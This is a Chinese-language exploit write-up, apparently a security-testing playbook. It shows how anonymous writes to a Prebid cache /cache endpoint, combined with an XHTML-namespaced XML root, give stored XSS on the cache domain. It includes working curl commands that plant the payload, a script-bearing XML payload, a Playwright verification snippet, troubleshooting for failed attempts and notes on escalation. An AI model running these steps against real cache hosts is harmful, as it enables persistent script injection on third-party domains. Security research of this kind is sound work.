# Prebid cache（/cache）匿名写入 XML + XHTML 命名空间根元素 → 缓存域内脚本执行

## 适用面
站点的广告栈（prebid.js / pageos 等）把 `cache.url` 指向某个 prebid-cache 实例（自建或供应商托管）。该实例 `/cache` 允许匿名 POST，`type` 只接受 `json|xml`，并支持调用方自带 `key`；`GET /cache?uuid=<key>` 原样回吐，`type=xml` 时固定 `Content-Type: application/xml`。攻击者可长期预置任意 XML 文档（ttl 自定）。

## 前置
- 无需任何认证/凭据；边缘（Cloudflare 等）不拦匿名 POST
- 「脚本真的执行」必须用真实浏览器判定，curl 只能证明 MIME

## 步骤

### 1) 匿名写入（自建 key，便于反复预置）
```bash
KEY=qa$(date +%s)
curl -sS --noproxy '*' -D - https://<CACHE_HOST>/cache \
  -H 'Content-Type: application/json' \
  --data-binary @- <<EOF
{"puts":[{"type":"xml","value":"<html xmlns=\"http://www.w3.org/1999/xhtml\"><head><title>QA</title></head><body><script>window.__x=1;document.body.setAttribute('data-x','1')</script><b>marker</b></body></html>","key":"$KEY","ttl":600}]}
EOF
# 判据：HTTP 200，{"responses":[{"uuid":"<KEY>"}]}
```

### 2) 读取回吐形态
```bash
curl -sS --noproxy '*' -D - "https://<CACHE_HOST>/cache?uuid=$KEY"
# 判据：200 + content-type: application/xml + body 与写入逐字节一致 + 无 content-disposition
```

### 3) 浏览器判定执行（唯一有效证据）
Playwright/Puppeteer 导航 `https://<CACHE_HOST>/cache?uuid=<KEY>`，读回：
- `document.contentType === 'application/xml'`
- `document.title` 被 XML 内 `<title>` 改写
- `window.__x === 1` 且 `document.body.getAttribute('data-x') === '1'`

三者同时成立 = 缓存域源内脚本执行（持久型存储 XSS）。

```python
# 片段
page.goto(url)
print(page.evaluate("""() => ({
  ct: document.contentType, t: document.title,
  flag: window.__x === 1, attr: document.body.getAttribute('data-x')
})"""))
```

## 为什么成立
- 服务端把 `type=xml` 原样存储、原样回吐，Content-Type 固定 `application/xml`，不做任何转义
- XML 根元素带 XHTML 命名空间（`xmlns="http://www.w3.org/1999/xhtml"`）时，Chrome 按 XHTML 渲染，内联 `<script>` 被执行
- 因此「匿名可写 + 根元素命名空间伪造」两个条件足够

## 失败时的常见原因
- `type` 传 `html`/`js`/其它 → 400 `type must be one of [json, xml]`（只收 json/xml，所以必须自己构造 XHTML 根）
- 根元素不是 `<html xmlns="http://www.w3.org/1999/xhtml">`（裸 `<script>` 根、或 svg 命名空间）→ 按纯 XML 展示/解析报错，不执行
- 只看 curl 的 `application/xml` 就下结论：MIME 正确 ≠ 脚本执行
- 目标新增 `X-Content-Type-Options: nosniff` 或 `Content-Disposition: attachment` → 执行被阻断，先确认这两个头不存在
- key 含特殊字符未 URL 编码 → 404/空响应

## 影响边界
需要把 `https://<CACHE_HOST>/cache?uuid=<KEY>` 送进受害者浏览器（iframe / window.open / 链接）。若主站存在把它载入**同源** iframe 的消费路径，可升级为受害站源内执行；否则仅是「该广告供应链缓存域」上的可匿名写入、可长期预置的脚本宿主。判定升级前务必枚举主站对该 cache 的消费路径（prebid 只对 mediaType=video|audio 用 cache，且 uuid 由服务端生成、不来自 URL/消息/存储，此时不可直接利用）。